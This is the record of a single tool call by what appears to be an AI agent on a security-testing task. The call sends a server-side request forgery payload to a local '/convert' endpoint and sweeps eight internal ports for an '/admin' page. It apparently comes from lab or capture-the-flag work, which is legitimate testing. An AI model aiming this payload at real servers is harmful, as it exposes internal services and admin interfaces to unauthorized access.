# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"body":"url=http%3A%2F%2F127.0.0.1%3A{{params(port)}}%2Fadmin","concurrent":1,"fuzztag":true,"keyword":"Error fetching","max-requests":8,"method":"POST","url":"http://127.0.0.1:32831/convert","variables":{"port":["5000","8000","8080","80","8888","3000","9000","5001"]}},"identifier":"ssrf_port_sweep"}
```

